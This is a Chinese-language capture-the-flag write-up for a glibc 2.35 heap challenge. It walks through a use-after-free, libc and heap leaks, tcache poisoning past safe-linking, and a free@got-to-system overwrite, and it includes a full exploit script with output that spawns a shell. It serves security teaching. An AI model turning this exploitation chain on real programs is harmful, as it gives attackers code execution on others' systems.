# CloudNote v1.0 题解

## 0. 题目信息

| 项目 | 内容 |
| --- | --- |
| 题目名 | CloudNote v1.0（云笔记） |
| 题型 | Pwn / Heap（UAF + tcache poisoning） |
| 架构 | x86-64 |
| 环境 | Ubuntu 22.04，glibc 2.35-0ubuntu3.15 |
| 保护 | Partial RELRO / NX / No canary / No PIE |
| 目标 | getshell 并读取 `flag.txt` |

本题在 `src/challenge/` 中提供源码、`Makefile`、编译好的二进制和 flag；在
`src/exp/exp.py` 中提供完整 exp；`src/exp/probe_offsets.py` 是换了 libc 版本后
重新标定偏移的辅助工具。

## 1. 程序结构

程序是一道菜单式堆题，把一个「笔记」表示为：

```c
typedef struct {
    long  size;   // 笔记内容长度
    char *data;   // malloc 得到的缓冲区
} Note;

static Note notes[16];
```

主循环提供五个功能：

```
1. New note      create_note(): 选空槽 -> 输入 size -> malloc -> 读入 size 字节
2. Edit note     edit_note()  : 按槽号，把该槽缓冲区的内容覆盖为新输入
3. Show note     show_note()  : 按槽号，write(1, data, size)
4. Delete note   delete_note(): 按槽号，free(notes[idx].data)
5. About
0. Exit
```

size 限制为 `0x10 ~ 0x4f0`。槽位是否「已被占用」由 `notes[idx].data != NULL`
判断。

保护检查（真实输出见 `assets/run_build.log`）：

```
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
Debuginfo:  Yes
```

`.got.plt` 位于 `0x404000`，其中 `free@got = 0x404018`；`notes` 位于
`0x4040a0`。No PIE 使得 GOT 与数据段地址全部固定。

## 2. 漏洞：delete 之后不置空指针

`delete_note()` 的实现是：

```c
free(notes[idx].data);
puts("note removed");
```

它只释放了堆块，**没有把 `notes[idx].data` 置为 `NULL`**，也没有维护任何
「已释放」状态。而 `show_note()` / `edit_note()` 的检查是：

```c
if (!valid_slot(idx) || notes[idx].data == NULL) { ... }
```

由于指针仍非空，释放之后：

- `show_note()` 仍然可以对已释放 chunk **读取**（UAF read）；
- `edit_note()` 仍然可以对已释放 chunk **写入**（UAF write）；
- `delete_note()` 甚至可以对同一槽再 free 一次（double free 入口）。

这是一处典型的 use-after-free。由于 glibc 2.35 在 `free()` 时会向 chunk 的
用户数据区写入 tcache/unsorted bin 元数据，UAF 读可以直接泄露堆地址与 libc
地址；UAF 写可以改写这些元数据，从而实施 tcache poisoning。

需要说明的是，glibc 2.29 起 tcache 增加了 double-free 检测，2.35 的 key 还是
一个**进程随机值**（不是早期版本里的 tcache 指针），所以直接对同一指针
`free()` 两次会 abort：

```
free(): double free detected in tcache 2
```

（证据见 `assets/run_doublefree.log`）。因此本题预期路线是 UAF 读写，而不是
无脑 double free；当然，选手也可以先用 UAF 写把 key 清零、再 free 构造
double free 变体，那属于另一条等价路线（见文末「多解讨论」）。

## 3. 堆布局与偏移

按 exp 中固定的分配顺序：

```python
create(0, 0x4F0, b"A"*0x4F0)   # A: 0x500 的 chunk，稍后 free 进 unsorted bin
create(1, 0x18,  b"B"*0x18)    # B: 防止 A 与 top 合并的 guard
create(2, 0x18,  b"C"*0x18)    # C: tcache 尾
create(3, 0x18,  b"D"*0x18)    # D: tcache 头（后面投毒它）
```

第一个 `malloc` 会触发 `tcache_init()`，在堆起始处分配
`tcache_perthread_struct`（chunk 大小 `0x290`）。之后的布局（用 gdb 实测，
证据见 `assets/run_gdb.log`）：

| 对象 | chunk 地址 | data（用户）地址 | 相对 heap base |
| --- | --- | --- | --- |
| tcache_perthread_struct | heap+0x000 | heap+0x010 | 0x000 |
| A（size 0x4F0 → chunk 0x500） | heap+0x290 | heap+0x2a0 | 0x2a0 |
| B（0x18 → 0x20） | heap+0x790 | heap+0x7a0 | 0x7a0 |
| C（0x18 → 0x20） | heap+0x7b0 | heap+0x7c0 | 0x7c0 |
| D（0x18 → 0x20） | heap+0x7d0 | heap+0x7e0 | 0x7e0 |

请求 0x10 或 0x18 字节都落到同一个 0x20 的 tcache bin，这一点后面会用到。

## 4. 利用思路

### 4.1 libc 泄露：unsorted bin

A 的 chunk 大小为 0x500，超过 tcache 的最大范围（`0x410`），所以
`free(A)` 会进入 **unsorted bin**。此时 glibc 会把 unsorted bin 头部的地址写入
A 的用户数据区：

```
A->fd = A->bk = main_arena + 0x60
```

`delete(0)` 之后直接 `show(0)`，读出 A 的前 16 字节就是两个相同的 libc 指针：

```
unsorted fd  = 0x7ac54521ace0
libc base    = 0x7ac545000000
```

本环境 `main_arena` 在 libc 内的偏移是 `0x21ac80`（可在 libc 反汇编中看到
`lea ... # 21ac80 <main_arena>`，见 `assets/run_tcache_asm.log`；也可以在 gdb
里用 `info proc mappings` 与 chunk 内容相减验证），因此：

```
libc_base = unsorted_fd - (0x21ac80 + 0x60) = unsorted_fd - 0x21ace0
```

### 4.2 堆泄露：tcache safe-linking

glibc 2.32 起 tcache 的 `fd` 使用 safe-linking 保护，存进去的值是

```
stored_fd = (chunk_addr >> 12) ^ next_ptr
```

即 `PROTECT_PTR(&chunk->next, next)`。把 C、D 依次 free 进 tcache[0x20] 后：

- C 在链表尾部，`next = NULL`，所以 `C->fd = (C >> 12) ^ 0 = C >> 12`；
- D 在链表头部，`D->fd = (D >> 12) ^ C`。

此时 `show(2)` 读 C 的前 8 字节：

```
tcache fd    = 0x3ea32
heap base    = 0x3ea32000
```

因为 C 位于堆的第一页内（偏移 0x7c0 < 0x1000，`(heap+C)->>12 == heap>>12`），
把泄露值左移 12 位就得到堆基址，于是

```
C = heap_base + 0x7c0
D = heap_base + 0x7e0
```

gdb 中可以直接验证 safe-linking 的解码公式（见 `assets/run_gdb.log`）：

```
(C->fd ^ (C>>12)) = 0x0          -> 尾节点 next 为 NULL
(D->fd ^ (D>>12)) = 0x4057c0     -> 正好是 C 的地址
```

顺便一提，UAF 读到的第二个 qword（chunk+8）是 tcache 的 key。本环境
`2.35-0ubuntu3.15` 的 key 是**进程级随机值**（两次运行分别得到完全不同的
随机数，见 `assets/run_probe.log`），不是 tcache 结构指针，所以它不能再被用作
堆泄露，这也是 2.35 相对早期版本的一处加固。

### 4.3 tcache poisoning

现在把 D（tcache 头部）的 `fd` 改写成「我们想让下一次 malloc 返回的地址」。
由于 safe-linking，需要写入：

```
D->fd = target ^ (D >> 12)
```

注意 tcache 的取出条件是 `tcache->counts[tc_idx] > 0`，而 `counts` 与链表长度
是分开记录的。我们一共 free 了 C、D 两个 chunk，所以 `counts[0x20] == 2`：

- 第 1 次 `malloc(0x10)`：返回 D，`counts` 变 1，链表头变成解码后的 target；
- 第 2 次 `malloc(0x10)`：`counts` 变 0，返回 target。

如果只 free 一个 chunk，`counts` 只有 1，第二次 malloc 会走慢路径而不会返回
伪造地址——这是 tcache poisoning 必须注意的细节。

投毒用 UAF 写完成：

```python
edit(3, p64(poison) + p64(0) + p64(0))   # edit 的长度是 D 原本的 size 0x18
```

### 4.4 目标选择：free@got 与对齐检查

我们希望把 `free@got` 改成 `system`，这样 `free(ptr)` 就等价于 `system(ptr)`。
但 glibc 2.35 的 tcache 取出路径上有一条对齐检查（libc 0xa51d7，见
`assets/run_tcache_asm.log`）：

```
a51d3: mov    (%rdx,%rdi,8),%rax    ; rax = tcache->entries[tc_idx]
a51d7: test   $0xf,%al
a51d9: jne    a5390                 ; malloc_printerr("malloc(): unaligned tcache chunk detected")
```

也就是说伪造 chunk 的用户地址必须 16 字节对齐。而 `free@got = 0x404018`
只有 8 字节对齐，直接把它当 target 会得到（见 `assets/run_unaligned.log`）：

```
malloc(): unaligned tcache chunk detected
```

所以把 target 下移 8 字节，改成 `0x404010`（即 `.got.plt[2]`，也是 16 字节
对齐的），然后写入 16 字节：

```
[0x404010] = 0x0000000000000000     # .got.plt[2]，懒绑定解析器槽
[0x404018] = system 的地址           # free@got
```

`.got.plt[2]` 只有「解析尚未绑定过的符号」时才会被用到；执行到这一步时，
后面会调用的 `puts/printf/read/atol` 都已经在前面阶段解析过了，所以覆盖它
不会影响程序运行。

还有一个细节：`tcache_get` 在返回 chunk 前会执行
`movq $0x0,0x8(%rax)` 把 key 字段清零。对伪造 chunk 来说，偏移 +8 正好是
`free@got`，所以它会被先清 0，随后我们的 16 字节写入再把它改写成 `system`。

不使用 `__free_hook` 的原因很简单：glibc 2.34 起 hook 系列符号已被移除，
本题环境里没有可用的 `__free_hook`。

### 4.5 触发

在投毒之前先创建一条内容为 `/bin/sh\0` 的笔记（槽 7）。GOT 被改写之后，
删除这条笔记会执行：

```
free(notes[7].data)  ->  system("/bin/sh")
```

随后就是普通的 shell 交互：

```
cat flag.txt; echo __SHELL_OK__
```

## 5. 完整 exp

```python
create(0, 0x4F0, b"A"*0x4F0)
create(1, 0x18,  b"B"*0x18)
create(2, 0x18,  b"C"*0x18)
create(3, 0x18,  b"D"*0x18)
create(7, 0x30,  b"/bin/sh\0".ljust(0x30, b"\0"))

# 1) libc leak
delete(0)
leak = show(0, 0x4F0)
libc_base = u64(leak[0:8]) - 0x21ACE0
libc.address = libc_base

# 2) heap leak
delete(2); delete(3)
leak = show(2, 0x18)
heap_base = u64(leak[0:8]) << 12
d_addr = heap_base + 0x7E0

# 3) tcache poisoning: counts == 2, so two mallocs are served
target = elf.got["free"] - 8          # 0x404010, 16-byte aligned
edit(3, p64(target ^ (d_addr >> 12)) + p64(0) + p64(0))

# 4) first malloc returns D, second returns 0x404010 and writes the GOT
create(5, 0x10, b"P"*0x10)
create(6, 0x10, p64(0) + p64(libc.sym["system"]))

# 5) free("/bin/sh") -> system("/bin/sh")
delete(7)                             # 之后交互: cat flag.txt
```

完整脚本（带 recv/send 同步、日志与断言）位于 `src/exp/exp.py`。

## 6. 运行结果

`src/exp/run.sh` 一键编译并运行（`assets/run_exp.log` 为真实终端记录）：

```
$ ./run.sh
[+] unsorted fd  = 0x7ac54521ace0
[+] libc base    = 0x7ac545000000
[+] system       = 0x7ac545050d70
[+] tcache fd    = 0x3ea32
[+] heap base    = 0x3ea32000
[+] C data       = 0x3ea327c0
[+] D data       = 0x3ea327e0
[*] poisoning tcache: D->fd = 0x43aa22 (target 0x404010)
[+] free@got(0x404018) -> system
[*] triggering free("/bin/sh")
flag{h34p_n0t3_n3v3r_f0rg3t_t0_null_th3_p01nt3r}
__SHELL_OK__
[+] flag = flag{h34p_n0t3_n3v3r_f0rg3t_t0_null_th3_p01nt3r}
```

在 ASLR 开启的情况下连续运行 20 次，20 次均成功读到 flag（见
`assets/run_stability.log`），利用链稳定。

## 7. 复现步骤

```bash
# 1. 编译
cd src/challenge && make

# 2. 运行 exp
cd ../exp && ./run.sh

# 可选：没有 gdb/手动验证偏移时，先跑标定脚本
python3 probe_offsets.py
```

如果换到其他 glibc 版本，需要修改 exp 顶部的三个常量：
`C_DATA_OFF`、`D_DATA_OFF`、`UNSORTED_FD_OFF`。`probe_offsets.py` 会直接读取
`/proc/<pid>/maps` 与 `/proc/<pid>/mem` 打印这些真实偏移，照着改即可。

## 8. 多解讨论

- **double free 变体**：先用 UAF 写把 C 的 tcache key 清零，再 free 一次即可
  绕过 double-free 检测，得到重叠 chunk，也可以完成 tcache poisoning。本题
  的 UAF 写路线更短。
- **目标不同**：GOT 之外还可以考虑 FSOP（改 `_IO_2_1_stdout_` / `_IO_list_all`）
  或覆盖 `exit` 的退出函数表；它们都能完成利用，但对 glibc 2.35 的 vtable 检查
  要求更高。
- **为什么不做 PIE**：题目刻意选择 No PIE，让选手把精力放在堆利用链上；如果要
  增加难度可以打开 PIE，选手需要先泄露代码段地址，利用链不变。
- **本题主线只有一条 UAF**，功能刻意做少（没有 off-by-one、没有堆溢出），
  保证题目可解、分析路径清晰。
